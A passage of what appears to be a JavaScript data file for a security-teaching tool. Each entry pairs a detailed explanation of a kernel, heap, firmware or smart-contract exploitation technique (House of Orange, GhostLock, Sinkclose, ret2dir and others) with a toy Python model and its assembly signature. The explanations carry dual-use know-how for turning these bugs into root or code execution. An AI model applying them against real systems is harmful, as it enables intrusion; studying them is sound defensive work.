entry = DirtyRingEntry(crafted_gfn, 255)
ring = KVMDirtyRing(slot)
result = ring.reset_dirty_gfn(entry)
spte = 7
cleared = slot.clear_writable(spte)
total = result + cleared + ring.oob_triggered
print(total)
`,
    badAsm: {
      patterns: ['addq', 'cmpq', 'movq', 'andq'],
      description: 'addq performs the unchecked u64 addition of offset + fls_mask that wraps around to a small value; cmpq compares the wrapped result against npages and jae falls through because the wrapped sum appears in-bounds; gfn_to_rmap\'s movq reads out-of-bounds from the rmap array using the pre-wrap offset; clear_writable\'s andq clears PT_WRITABLE_MASK on the target shadow page table entry — flipping the host page from read-only to writable and enabling guest-to-host escape',
    },
  },
  {
    id: 'xfs-reflink-race',
    name: 'XFS REFLINK RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Concurrent O_DIRECT writes race on a reflinked XFS file — stale metadata lets writer bypass COW and overwrite the original block, corrupting protected files for root.',
    explanation:
      'XFS reflink race (CVE-2026-64600 / RefluXFS, CWE-362) exploits a race condition in the Linux kernel\'s ' +
      'XFS copy-on-write path that lay dormant for nine years since kernel 4.11 (2017). When two concurrent ' +
      'O_DIRECT writers target the same reflinked file, the kernel drops the inode lock while waiting for ' +
      'transaction log space. A second writer completes its full COW cycle — allocating a new block, remapping ' +
      'the file, and dropping the original block\'s reference count to 1 — before the first writer resumes. ' +
      'The first writer sees refcount=1, concludes the block is private (not shared), and writes in-place to ' +
      'the physical block that now solely backs the reflink source — bypassing COW entirely. An unprivileged ' +
      'local user overwrites /etc/passwd or setuid binaries on-disk, gaining passwordless root that persists ' +
      'across reboots and leaves no kernel log artifacts. Qualys estimates over 16.4 million systems are affected. ' +
      'The attack bypasses SELinux Enforcing mode, container boundaries, and file integrity monitoring because it ' +
      'operates at the filesystem allocation layer below all access-control checks. The fix verifies block ' +
      'ownership after reacquiring the inode lock, closing the stale-metadata window. ' +
      'In the assembly, cmpl checks the refcount field — the first writer\'s check sees refcount=1 (stale) after ' +
      'the second writer has decremented it; movl writes the attacker payload directly into the original block\'s ' +
      'data slot instead of allocating a COW copy, silently corrupting the on-disk file.',
    code:
`# CVE pattern: XFS reflink COW race — stale refcount bypasses copy
class XFSBlock:
    def __init__(self, data, refcount):
        self.data = data
        self.refcount = refcount
        self.owner = 0
        self.cow_done = 0

    def read(self):
        result = self.data + self.refcount
        return result

class Writer:
    def __init__(self, writer_id):
        self.writer_id = writer_id
        self.lock_held = 0
        self.wrote = 0

    def acquire_lock(self):
        self.lock_held = 1
        return self.lock_held

    def drop_lock_for_log(self):
        self.lock_held = 0
        return self.lock_held

    def cow_write(self, block, payload):
        if block.refcount <= 1:
            block.data = payload
            self.wrote = 1
        else:
            block.cow_done = 1
        return block.data

class COWCycle:
    def __init__(self, new_block_addr):
        self.new_block = new_block_addr
        self.completed = 0

    def remap_and_drop(self, block):
        block.refcount -= 1
        self.completed = 1
        return block.refcount

blk = XFSBlock(4196352, 2)
w1 = Writer(1)
w2 = Writer(2)
w1.acquire_lock()
w1.drop_lock_for_log()
cow = COWCycle(8388608)
w2.acquire_lock()
cow.remap_and_drop(blk)
w1.acquire_lock()
w1.cow_write(blk, 3735928559)
hijacked = blk.read()
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'cmpl checks block.refcount after the inode lock was dropped and reacquired — the second writer decremented it to 1 in the race window; movl writes the attacker payload (0xDEADBEEF) directly into the original block\'s data slot instead of a COW copy, silently corrupting the on-disk file backing /etc/passwd or a setuid binary for persistent root access',
    },
  },
  {
    id: 'house-of-orange',
    name: 'HOUSE OF ORANGE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Heap overflow corrupts the top chunk size, tricking sysmalloc into freeing it to the unsorted bin — arbitrary write without ever calling free().',
    explanation:
      'House of Orange (HITCON 2016, CWE-122) is a heap exploitation technique that achieves arbitrary write ' +
      'without requiring any call to free() or delete — only a heap buffer overflow and malloc. The attacker ' +
      'overflows into the wilderness (top) chunk\'s size field, shrinking it to a value smaller than the next ' +
      'allocation request while keeping the PREV_INUSE bit set and the size page-aligned. When malloc cannot ' +
      'satisfy the request from the corrupted top chunk, glibc\'s sysmalloc invokes _int_free() on the old top ' +
      'chunk, placing it into the unsorted bin — a free that the program never asked for. The attacker now ' +
      'controls the freed chunk\'s fd/bk pointers through the same overflow, enabling an unsorted bin attack to ' +
      'overwrite _IO_list_all with a pointer to a forged _IO_FILE structure. On the next failed allocation or ' +
      'abort, glibc traverses the corrupted file-stream chain and calls a vtable function pointer the attacker ' +
      'controls — typically system("/bin/sh"). The technique was widely used in CTF exploitation and real-world ' +
      'chains before glibc 2.24 added _IO_FILE vtable verification and glibc 2.26 removed the malloc_printerr ' +
      'path to _IO_flush_all_lockp; modern variants (House of Kiwi, House of Emma) bypass these checks. ' +
      'In the assembly, movl writes the attacker\'s undersized value (0xFF0) into the top chunk\'s size field; ' +
      'cmpl compares the next allocation request against this corrupted size, branching into the sysmalloc path ' +
      'that calls _int_free on the old top chunk and inserts it into the unsorted bin.',
    code:
`# CVE pattern: corrupt top chunk size — sysmalloc frees it without free()
class TopChunk:
    def __init__(self, base, size):
        self.base = base
        self.size = size
        self.prev_inuse = 1
        self.freed = 0

class UnsortedBin:
    def __init__(self):
        self.head = 0
        self.count = 0

    def insert(self, addr):
        self.head = addr
        self.count += 1
        return self.count

class Exploiter:
    def __init__(self, overflow_val):
        self.overflow_val = overflow_val
        self.got_shell = 0

    def corrupt_top(self, top):
        top.size = self.overflow_val
        return top.size

    def trigger(self, top, unsorted, request):
        if request > top.size:
            top.freed = 1
            unsorted.insert(top.base)
            self.got_shell = 1
        return self.got_shell

top = TopChunk(6291456, 131072)
ubin = UnsortedBin()
exp = Exploiter(4080)
exp.corrupt_top(top)
exp.trigger(top, ubin, 8192)
leaked = ubin.head + top.prev_inuse
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl overwrites the top chunk\'s size field with the attacker\'s undersized value (0xFF0); cmpl compares the allocation request against the corrupted size — the request exceeds it, branching into sysmalloc which calls _int_free on the old top chunk and places it in the unsorted bin, achieving a free-without-free primitive for unsorted bin attack into _IO_FILE vtable hijack',
    },
  },
  {
    id: 'tls-canary-bypass',
    name: 'TLS CANARY MASTER OVERWRITE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Buffer overflow extends into thread-local storage, overwriting the canary master at fs:0x28 so the stack canary check passes despite a smashed return address.',
    explanation:
      'On x86-64 Linux, every function prologue copies the stack canary from the thread-local storage segment ' +
      'register (fs:0x28) into the stack frame, and the epilogue\'s xorl/cmpl compares them — a mismatch triggers ' +
      '__stack_chk_fail and aborts the process, blocking classic stack smashing. TLS canary master overwrite ' +
      '(CWE-121 / CWE-693) defeats this defense entirely: if the overflow is large enough to reach the adjacent TLS ' +
      'region — which on glibc sits at a known offset from each thread\'s stack — the attacker overwrites the master ' +
      'canary value at fs:0x28 to match the value already written over the stack canary. Both copies now agree, ' +
      '__stack_chk_fail never fires, and the overwritten return address takes effect on ret. ' +
      'CVE-2023-4911 (Looney Tunables, CVSS 7.8) exploited exactly this mechanism: a buffer overflow in glibc\'s ' +
      'dynamic linker (ld.so) caused by GLIBC_TUNABLES environment variable processing extended into the TLS area, ' +
      'enabling return-address hijack for local privilege escalation to root on Debian, Ubuntu, Fedora, and all ' +
      'major Linux distributions — multiple public exploits achieved root in under a second. CVE-2020-1751 (glibc ' +
      'glob GLOB_TILDE overflow) similarly allowed overwriting TLS memory from an adjacent stack buffer. ' +
      'In the assembly, movl stores the attacker\'s chosen value into both the stack canary slot and the TLS master ' +
      'field; the epilogue\'s cmpl compares them — both hold 0x41414141, so je skips __stack_chk_fail entirely, ' +
      'and the overwritten return address (0xDEADBEEF) takes effect when ret pops it into %rip.',
    code:
`# CVE pattern: overflow into TLS overwrites canary master — check passes
class ThreadLocal:
    def __init__(self, canary, dtv_ptr):
        self.canary_master = canary
        self.dtv_ptr = dtv_ptr
        self.errno_val = 0
        self.corrupted = 0

class VulnFrame:
    def __init__(self, tls):
        self.buf_size = 64
        self.local_data = 0
        self.canary = tls.canary_master
        self.saved_rbp = 4196352
        self.ret_addr = 4196608

    def check_canary(self, tls):
        if self.canary == tls.canary_master:
            return 1
        return 0

    def overflow_into_tls(self, tls, payload, hijack_addr):
        tls.canary_master = payload
        self.canary = payload
        self.ret_addr = hijack_addr
        tls.corrupted = 1
        return self.ret_addr

tls = ThreadLocal(305419896, 4217856)
frame = VulnFrame(tls)
frame.overflow_into_tls(tls, 1094795585, 3735928559)
passed = frame.check_canary(tls)
hijacked = frame.ret_addr + passed
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl'],
      description: 'movl overwrites both the stack canary slot and the TLS canary master (fs:0x28) with the same attacker-chosen value (0x41414141); cmpl compares them — both match, so je skips __stack_chk_fail entirely, and the overwritten return address (0xDEADBEEF) takes effect when ret pops it into %rip',
    },
  },
  {
    id: 'reentrancy-drain',
    name: 'REENTRANCY ATTACK',
    severity: 'CRITICAL',
    category: 'Access Control',
    description: 'External callback re-enters a function before its state update completes, allowing repeated withdrawals that drain funds past the balance check.',
    explanation:
      'Reentrancy (CWE-841 / SWC-107) occurs when a function performs an external call — a transfer, callback, ' +
      'or delegate — before updating its own state. The external call hands execution to attacker-controlled code, ' +
      'which immediately re-invokes the same function; the re-entrant call sees the original, un-decremented ' +
      'balance and passes the guard check again, draining funds past the intended limit. ' +
      'The most devastating exploit in blockchain history: on June 17, 2016, an attacker exploited a reentrancy ' +
      'bug in The DAO\'s splitDAO function on Ethereum, recursively calling withdraw() through a fallback ' +
      'function before the balance was decremented — draining 3.6 million ETH (~$60M at the time) into a child ' +
      'DAO. The attack triggered an emergency hard fork at block 1,920,000 that split Ethereum and Ethereum ' +
      'Classic permanently. The pattern recurs across DeFi: Curve Finance lost $70M in July 2023 via a Vyper ' +
      'compiler bug that disabled reentrancy guards, and dForce lost $3.6M to a read-only reentrancy in 2023. ' +
      'Beyond smart contracts, kernel callback chains (notifier_call_chain in Linux) and reentrant signal ' +
      'handlers exhibit the same structural flaw — CVE-2019-18634 (sudo) exploited reentrant tgetpass processing. ' +
      'In the assembly, cmpl compares the unchanged balance field against the withdrawal amount on every ' +
      'reentrant check call — the addl that accumulates pending transfers never triggers a corresponding ' +
      'subl from balance until finalize runs after the attack loop completes. The absence of a balance-decrement ' +
      'instruction between successive cmpl checks is the assembly-level signature of the vulnerability.',
    code:
`# CVE pattern: state update after external call — reentrant callback drains
class Vault:
    def __init__(self, deposit):
        self.balance = deposit
        self.pending = 0
        self.send_count = 0
        self.locked = 0

    def check(self, amount):
        if self.balance >= amount:
            return 1
        return 0

    def send(self, amount):
        self.pending += amount
        self.send_count += 1
        return self.send_count

    def finalize(self):
        self.balance -= self.pending
        self.locked = 1
        return self.balance

class Callback:
    def __init__(self, steal):
        self.per_call = steal
        self.drained = 0
        self.entries = 0

vault = Vault(500)
attacker = Callback(100)
i = 0
while i < 8:
    ok = vault.check(attacker.per_call)
    if ok == 1:
        vault.send(attacker.per_call)
        attacker.drained += attacker.per_call
        attacker.entries += 1
    i += 1
vault.finalize()
result = attacker.drained
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'addl'],
      description: 'cmpl compares the unchanged balance field against amount on every reentrant check — it passes all 8 times because no subl decrements balance between calls; addl accumulates 800 in pending from a 500-balance vault, and the balance-decrement movl in finalize() runs only after the drain loop completes',
    },
  },
  {
    id: 'shadow-mmu-vm-escape',
    name: 'SHADOW MMU VM ESCAPE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'KVM shadow MMU reuses a cached shadow page on GFN match alone without comparing the role field, causing role confusion that corrupts host kernel memory from inside a guest VM.',
    explanation:
      'Shadow MMU role confusion (CWE-416 / CWE-843) exploits a missing comparison in KVM\'s shadow page table ' +
      'management. When hardware-assisted nested paging is unavailable or disabled, KVM maintains "shadow" page tables ' +
      'that translate guest-virtual addresses directly to host-physical addresses. Each shadow page is identified by ' +
      'a (gfn, role) tuple — the guest frame number and a role field encoding page size (4KB vs 2MB), direct/indirect ' +
      'mapping mode, and access permissions. The function kvm_mmu_get_child_sp(), which fetches or reuses cached ' +
      'shadow pages, compared only the GFN and never checked the role. A malicious guest triggers a page-size ' +
      'transition — changing a 2MB large page (role.direct=1) to a 4KB small page (role.direct=0) at the same GFN — ' +
      'and KVM reuses the stale large-page shadow entry. The reverse-map (rmap) now points to a shadow PTE that ' +
      'references the wrong page-table level; when KVM later zaps or reclaims that shadow page, it frees host memory ' +
      'still referenced by the mismatched entry — a use-after-free in host kernel address space. ' +
      'CVE-2026-53359 (Januscape) exploited this exact primitive: the bug existed in the shadow MMU code shared by ' +
      'both Intel VMX and AMD SVM for 16 years (since August 2010), making it the first publicly known guest-to-host ' +
      'escape targeting both CPU vendors simultaneously. It was actively exploited as a zero-day in Google\'s kvmCTF ' +
      'competition before disclosure, underscoring real-world exploitability against multi-tenant cloud platforms. ' +
      'In the assembly, cmpl compares cached_gfn against the requested GFN — no cmpl for the role field follows; ' +
      'movl reuses the stale shadow page entry with the wrong role, and after zap_stale frees it, addl in ' +
      'reclaim_page reads the freed slot where the attacker has sprayed uid=0, crossing the VM isolation boundary.',
    code:
`# CVE pattern: shadow MMU reuses page on GFN match — role mismatch corrupts host
class ShadowPage:
    def __init__(self, gfn, role):
        self.gfn = gfn
        self.role = role
        self.host_pte = 0
        self.rmap_valid = 1

    def link_rmap(self, host_addr):
        self.host_pte = host_addr
        self.rmap_valid = 1
        return self.host_pte

class ShadowMMU:
    def __init__(self, capacity):
        self.capacity = capacity
        self.cached_gfn = 0
        self.cached_role = 0
        self.reused = 0

    def get_child_sp(self, gfn, new_role):
        if gfn == self.cached_gfn:
            self.reused = 1
        else:
            self.cached_gfn = gfn
            self.cached_role = new_role
        return self.reused

    def zap_stale(self, sp):
        sp.host_pte = 0
        sp.rmap_valid = 0
        return sp.rmap_valid

class HostKernel:
    def __init__(self, base):
        self.base = base
        self.cred_uid = 1000
        self.cred_gid = 1000
        self.escaped = 0

    def reclaim_page(self, payload):
        self.cred_uid = payload
        self.cred_gid = payload
        self.escaped = 1
        return self.escaped

mmu = ShadowMMU(512)
sp = ShadowPage(1024, 1)
sp.link_rmap(4196352)
mmu.get_child_sp(1024, 1)
mmu.get_child_sp(1024, 0)
mmu.zap_stale(sp)
host = HostKernel(4196352)
host.reclaim_page(0)
leaked = host.cred_uid + host.escaped
print(leaked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl compares cached_gfn against the requested GFN but no subsequent cmpl checks the role field — movl reuses the stale shadow page entry with the wrong role (direct=1 when direct=0 was needed); after zap_stale\'s movl frees the host PTE, reclaim_page\'s movl overwrites cred_uid to 0 in the same stack offset, and addl sums the escalated values — crossing the VM isolation boundary to achieve host-level root',
    },
  },
  {
    id: 'ghostlock-stack-uaf',
    name: 'GHOSTLOCK STACK UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'rt_mutex cleanup clears the wrong thread\'s pi_blocked_on, leaving a dangling pointer to a freed kernel stack frame — use-after-free to root and container escape.',
    explanation:
      'GhostLock (CVE-2026-43499 / CWE-416, CVSS 7.8) is a use-after-free in the Linux kernel\'s real-time ' +
      'mutex (rtmutex) priority-inheritance code, hidden for 15 years in every kernel from 2.6.39 (2011) through 7.0. ' +
      'The bug lives in remove_waiter() in kernel/locking/rtmutex.c: on the FUTEX_WAIT_REQUEUE_PI proxy path, it ' +
      'clears pi_blocked_on on the requeuer thread instead of the actual waiter. The waiter returns to userspace with ' +
      'pi_blocked_on still pointing at the rt_mutex_waiter struct on its own syscall stack frame — memory freed the ' +
      'instant the syscall returns. Any later PI chain walk through the task follows the dangling pointer into ' +
      'recycled kernel stack memory. Crucially, the freed object sits on the kernel stack, not the heap — making the ' +
      'target deterministic and bypassing heap randomization defenses like CONFIG_RANDOM_KMALLOC_CACHES. ' +
      'Nebula Security\'s public exploit achieves root from an unprivileged process in ~5 seconds at 97% reliability, ' +
      'and works from inside containers to escape to the host kernel. No special privileges, capabilities, namespaces, ' +
      'or hardware are required — only CONFIG_FUTEX_PI, which is the default on every major distribution. ' +
      'In the assembly, movl stores the waiter struct\'s fields (priority, task pointer) into stack slots during the ' +
      'PI lock acquisition; after the syscall returns, those slots are freed but pi_blocked_on still references them — ' +
      'a subsequent addl in pi_chain_walk reads the stale priority and task pointer from the recycled stack frame, ' +
      'where the attacker has sprayed controlled values via a second thread\'s syscall frame.',
    code:
`# CVE pattern: remove_waiter clears wrong thread — stack UAF on return
class PIWaiter:
    def __init__(self, prio, task_ptr):
        self.prio = prio
        self.task_ptr = task_ptr
        self.blocked_on = 1
        self.on_stack = 1

    def clear_blocked(self):
        self.blocked_on = 0
        return self.blocked_on

class RTMutex:
    def __init__(self, owner):
        self.owner = owner
        self.waiter_count = 0
        self.pi_chain = 0

    def add_waiter(self, waiter):
        self.waiter_count += 1
        self.pi_chain = waiter.prio
        return self.waiter_count

    def remove_waiter_buggy(self, requeuer, waiter):
        requeuer.blocked_on = 0
        self.waiter_count -= 1
        return waiter.blocked_on

class StackFrame:
    def __init__(self, base):
        self.base = base
        self.stale_prio = 0
        self.stale_task = 0

    def recycle(self, payload_prio, payload_task):
        self.stale_prio = payload_prio
        self.stale_task = payload_task
        return self.stale_prio

    def pi_chain_walk(self):
        result = self.stale_prio + self.stale_task
        return result

mtx = RTMutex(1000)
waiter = PIWaiter(99, 4196352)
requeuer = PIWaiter(50, 4196608)
mtx.add_waiter(waiter)
still_set = mtx.remove_waiter_buggy(requeuer, waiter)
frame = StackFrame(4196352)
frame.recycle(0, 3735928559)
leaked = frame.pi_chain_walk()
print(leaked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the waiter\'s priority and task pointer into stack slots during PI lock acquisition; remove_waiter_buggy\'s movl clears requeuer.blocked_on instead of waiter.blocked_on — after the syscall returns, recycle\'s movl overwrites the freed stack frame with attacker-controlled values (0xDEADBEEF); addl in pi_chain_walk sums the stale fields from recycled memory, following the dangling pi_blocked_on pointer into attacker-controlled data',
    },
  },
  {
    id: 'unsorted-bin-attack',
    name: 'UNSORTED BIN ATTACK',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Corrupted bk pointer in an unsorted bin chunk causes malloc to write a libc address to an arbitrary location, enabling further exploitation.',
    explanation:
      'The unsorted bin attack is a glibc heap exploitation technique that weaponizes the malloc allocator\'s ' +
      'free-list bookkeeping. When a freed chunk resides in the unsorted bin, its fd and bk pointers form a ' +
      'doubly-linked list managed by _int_malloc(). During the next allocation, malloc removes the victim ' +
      'chunk and performs `bck->fd = unsorted_chunks(av)` — writing the address of main_arena+88 (a known ' +
      'libc address) to wherever bk points. If the attacker corrupts the chunk\'s bk pointer via a heap ' +
      'overflow or use-after-free, this write lands at an arbitrary target: typically global_max_fast ' +
      '(expanding the fastbin range to enable fastbin-dup attacks on larger allocations), _IO_list_all ' +
      '(for FSOP file-stream hijacking), or __abort_msg. The write value is always the same libc address, ' +
      'but its sheer magnitude (~0x7f…) is enough to corrupt size-based guards and boolean flags. ' +
      'CVE-2018-1000001 (glibc getcwd realpath buffer underflow) was exploited using unsorted bin corruption ' +
      'to overwrite global_max_fast and chain into fastbin-based arbitrary write for local privilege ' +
      'escalation to root. CVE-2024-2961 (glibc iconv ISO-2022-CN-EXT overflow, CVSS 8.8) produced a 1–3 ' +
      'byte out-of-bounds write adjacent to heap metadata that was weaponized via unsorted bin corruption ' +
      'for PHP remote code execution across Debian, Ubuntu, and RHEL. glibc 2.29 added integrity checks ' +
      '(`bck->fd != unsorted_chunks(av)`) that abort on corrupted doubly-linked lists, but these are ' +
      'bypassable when the attacker can also forge the fd pointer via a second overlapping corruption primitive. ' +
      'In the assembly, `movl` stores the corrupted bk value (the attacker\'s target address) into the ' +
      'chunk\'s bk field; remove_from_unsorted\'s `addl` computes arena_addr+88 (the libc value written to ' +
      'the target) and `movl` deposits it into max_fast — no integrity check (`cmpl` comparing bk->fd) ' +
      'appears before the write, letting the libc address overwrite the target for further exploitation.',
    code:
`# CVE pattern: corrupted bk in unsorted bin — malloc writes libc addr to target
class UnsortedChunk:
    def __init__(self, size):
        self.size = size
        self.fd = 0
        self.bk = 0
        self.freed = 0

    def free_chunk(self, bin_addr):
        self.fd = bin_addr
        self.bk = bin_addr
        self.freed = 1
        return self.freed

    def corrupt_bk(self, target_addr):
        self.bk = target_addr
        return self.bk

class MallocState:
    def __init__(self, arena_addr):
        self.arena_addr = arena_addr
        self.max_fast = 128
        self.bins_bk = 0

    def remove_from_unsorted(self, chunk):
        bck_val = chunk.bk
        libc_write = self.arena_addr + 88
        self.bins_bk = bck_val
        self.max_fast = libc_write
        return libc_write

    def alloc_fast(self):
        result = self.max_fast + self.bins_bk
        return result

arena = 3959422976
chunk = UnsortedChunk(144)
chunk.free_chunk(arena)
target = arena + 224
chunk.corrupt_bk(target)
state = MallocState(arena)
written = state.remove_from_unsorted(chunk)
hijacked = state.alloc_fast()
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'addl'],
      description: 'movl stores the corrupted bk value (attacker\'s target address) into the chunk\'s bk field without integrity validation; remove_from_unsorted\'s addl computes arena_addr+88 (the libc main_arena address) and movl writes it into the max_fast slot — no cmpl integrity check verifies bk->fd before the write, so the libc address overwrites global_max_fast, expanding the fastbin range for a follow-up fastbin-dup arbitrary write',
    },
  },
  {
    id: 'sinkclose-smm',
    name: 'SINKCLOSE SMM HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Improper MSR validation lets ring 0 re-enable TClose remapping, redirecting SMM execution from locked SMRAM to attacker-controlled DRAM for ring -2 code execution.',
    explanation:
      'Sinkclose (CVE-2023-31315, CVSS 7.5) exploits improper validation of model-specific registers (MSRs) on AMD ' +
      'CPUs to escalate from ring 0 (OS kernel) to ring -2 (System Management Mode) — the most privileged execution ' +
      'mode on x86, below the hypervisor and invisible to all OS-level security software. SMM code runs from SMRAM, ' +
      'a dedicated memory region locked by the TSEG controller during boot; once SmmLock is set in the HWCR MSR ' +
      '(0xC0010015), the firmware assumes SMRAM is immutable. AMD\'s TClose compatibility feature (bit 15 of the ' +
      'SMM_TSEG_MASK MSR 0xC0010113) remaps SMRAM-range accesses to regular DRAM during early initialization for ' +
      'legacy device compatibility — TClose should be disabled and locked before the OS loads. The vulnerability: ' +
      'even with SmmLock set, ring 0 code can still write to the SMM_TSEG_MASK MSR and re-enable the TClose bit. ' +
      'The attacker places a malicious SMI handler in DRAM at the SMRAM entry-point address, re-enables TClose, ' +
      'then triggers a System Management Interrupt (SMI). The CPU enters SMM but TClose remaps the SMRAM fetch to ' +
      'DRAM — executing the attacker\'s code at ring -2. This enables undetectable firmware implants (bootkits, ' +
      'rootkits) that survive OS reinstalls, disk wipes, and most firmware updates. Discovered by IOActive ' +
      'researchers Enrique Nissim and Krzysztof Okupski, presented at DEF CON 32 (August 2024), the flaw existed ' +
      'in every AMD CPU since 2006 — affecting all Ryzen, EPYC, and Threadripper families. ' +
      'In the assembly, `movl` writes the attacker\'s payload into the dram_handler slot (simulating DRAM code ' +
      'placement); enable_tclose\'s `movl` sets tclose_bit = 1 without any `cmpl` guard verifying SmmLock — ' +
      '`addl` in trigger_smi routes execution through the remapped DRAM handler instead of locked SMRAM, ' +
      'granting ring -2 code execution.',
    code:
`# CVE pattern: MSR TClose re-enabled after SmmLock — ring0 to ring-2
class SMRAM:
    def __init__(self, handler, base):
        self.handler = handler
        self.base = base
        self.locked = 0

    def lock(self):
        self.locked = 1
        return self.locked

    def read_handler(self):
        result = self.handler + self.base
        return result

class MSRConfig:
    def __init__(self, smm_lock):
        self.smm_lock = smm_lock
        self.tclose_bit = 0
        self.tseg_mask = 0

    def enable_tclose(self):
        self.tclose_bit = 1
        self.tseg_mask = self.smm_lock + self.tclose_bit
        return self.tclose_bit

class CPU:
    def __init__(self, ring_level):
        self.ring_level = ring_level
        self.dram_handler = 0
        self.executed = 0

    def place_payload(self, payload):
        self.dram_handler = payload
        return self.dram_handler

    def trigger_smi(self, msr, smram):
        if msr.tclose_bit == 1:
            result = self.dram_handler
        else:
            result = smram.handler
        self.ring_level = 0 - 2
        self.executed = 1
        return result

smram = SMRAM(4196352, 2684354560)
smram.lock()
msr = MSRConfig(1)
cpu = CPU(0)
cpu.place_payload(3735928559)
msr.enable_tclose()
hijacked = cpu.trigger_smi(msr, smram)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'addl'],
      description: 'movl writes the attacker\'s payload (0xDEADBEEF) into the dram_handler slot simulating DRAM code placement; enable_tclose\'s movl sets tclose_bit = 1 without any cmpl guard verifying SmmLock status — trigger_smi\'s cmpl checks tclose_bit == 1 and routes execution through the DRAM handler instead of locked SMRAM, granting ring -2 SMM code execution below the OS and hypervisor',
    },
  },
  {
    id: 'ret2dir-physmap',
    name: 'RET2DIR PHYSMAP BYPASS',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Kernel physmap mirrors user-controlled pages at kernel-space addresses, bypassing SMEP/SMAP to execute attacker shellcode as ring 0.',
    explanation:
      'Return-to-direct-mapped memory (ret2dir) exploits a fundamental design choice in OS kernels: the physmap ' +
      '(direct-map) region maps ALL physical RAM at a fixed kernel virtual address offset for fast access. Every ' +
      'user-space page has a kernel-space "synonym" — a second virtual address in the physmap pointing to the same ' +
      'physical frame. SMEP (Supervisor Mode Execution Prevention) blocks the kernel from executing user-space ' +
      'virtual addresses, but the physmap synonym is a kernel address, so SMEP does not fire. The attacker sprays ' +
      'user-space pages with shellcode via mmap(), computes their physmap synonyms (user_phys_addr + physmap_base), ' +
      'then uses any kernel function-pointer overwrite to redirect execution into the physmap. Because the spray ' +
      'covers megabytes of contiguous physical memory, the landing is near-deterministic even without a kernel ' +
      'info leak. Presented at USENIX Security 2014 by Kemerlis et al. and demonstrated against CVE-2013-2094 ' +
      '(Linux perf_event_open), CVE-2013-1763 (sock_diag), and CVE-2013-0268 (/dev/cpu MSR write) — all three ' +
      'gave local root on kernels with SMEP, KERNEXEC, and kGuard enabled. The technique works across x86, ' +
      'x86-64, AArch32, and AArch64. CVE-2017-5123 (waitid stack write) was later exploited via physmap spray ' +
      'to bypass both SMEP and SMAP on hardened kernels. Modern mitigations include marking the physmap NX ' +
      '(CONFIG_STRICT_KERNEL_RWX) and exclusive page-frame ownership, but data-only ret2dir variants that corrupt ' +
      'kernel data structures through the physmap synonym remain viable. ' +
      'In the assembly, movl loads the shellcode marker (0xDEADBEEF) into the user page\'s stack slot; addl in ' +
      'compute_synonym adds physmap_base to the user physical address, producing the kernel synonym; movl in ' +
      'hijack_fptr overwrites the function pointer with the synonym address — cmpl finds the synonym lies in ' +
      'kernel range so SMEP does not trigger, and the kernel executes the attacker\'s shellcode from the physmap.',
    code:
`# CVE pattern: physmap synonym bypasses SMEP — user shellcode runs as ring 0
class UserPage:
    def __init__(self, phys_addr, data):
        self.phys_addr = phys_addr
        self.data = data
        self.mapped = 1

class PhysMap:
    def __init__(self, base, size):
        self.base = base
        self.size = size
        self.synonym = 0
        self.resolved = 0

    def compute_synonym(self, user_phys):
        self.synonym = self.base + user_phys
        self.resolved = 1
        return self.synonym

class KernelTarget:
    def __init__(self, fptr, stack_canary):
        self.fptr = fptr
        self.stack_canary = stack_canary
        self.smep_active = 1
        self.executed = 0

    def hijack_fptr(self, new_addr):
        self.fptr = new_addr
        return self.fptr

    def dispatch(self, kernel_base):
        if self.fptr >= kernel_base:
            result = self.fptr + self.smep_active
        else:
            result = 0
        self.executed = 1
        return result

shellcode = 3735928559
user = UserPage(1048576, shellcode)
physmap = PhysMap(4227858432, 268435456)
synonym = physmap.compute_synonym(user.phys_addr)
target = KernelTarget(4196352, 305419896)
target.hijack_fptr(synonym)
hijacked = target.dispatch(4194304)
print(hijacked)
`,
    badAsm: {
      patterns: ['addl', 'cmpl', 'movl'],
      description: 'movl loads the shellcode marker (0xDEADBEEF) into the user page slot; addl in compute_synonym adds physmap_base to the user physical address, producing a kernel-space synonym; movl in hijack_fptr overwrites the function pointer with the synonym — cmpl in dispatch verifies fptr >= kernel_base so SMEP does not block execution, and the kernel runs attacker shellcode from the physmap-mapped user page',
    },
  },
  {
    id: 'exit-handler-hijack',
    name: 'EXIT HANDLER HIJACK',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Attacker overwrites an atexit-registered function pointer so program cleanup redirects execution to malicious code.',
    explanation:
      'Exit handler hijacking targets the __exit_funcs linked list in glibc — the internal data structure ' +
      'that stores function pointers registered via atexit() and on_exit(). When a process calls exit(), ' +
      'the runtime iterates this list and calls each registered handler in LIFO order. If an attacker ' +
      'has an arbitrary write primitive (heap overflow, format string, or dangling pointer), they can ' +
      'overwrite a function pointer in the exit handler table with the address of system() or a one-gadget ' +
      'RCE, gaining code execution the moment the program exits normally — no crash required. Modern glibc ' +
      'applies PTR_MANGLE (rotate right 0x11 bits, XOR with a per-thread secret at fs:[0x30]) to each ' +
      'stored pointer, but if the attacker can also leak or corrupt the TLS guard value, the mangling is ' +
      'fully defeated. This technique surged in importance after glibc 2.34 removed __malloc_hook and ' +
      '__free_hook (2021), eliminating the traditional heap exploitation endgame and making __exit_funcs ' +
      'the primary remaining writable function-pointer table in libc. Documented extensively in CTF ' +
      'exploitation research (binholic 2017, HackTricks WWW2Exec series) and used in real exploit chains ' +
      'targeting CVE-2022-23222 (Linux eBPF verifier) and CVE-2023-4911 (Looney Tunables glibc ld.so). ' +
      'In the assembly, movl stores the legitimate cleanup address into each ExitFuncList slot during ' +
      'register(); corrupt_slot\'s movl overwrites slot_1 with the system() address — the same stack ' +
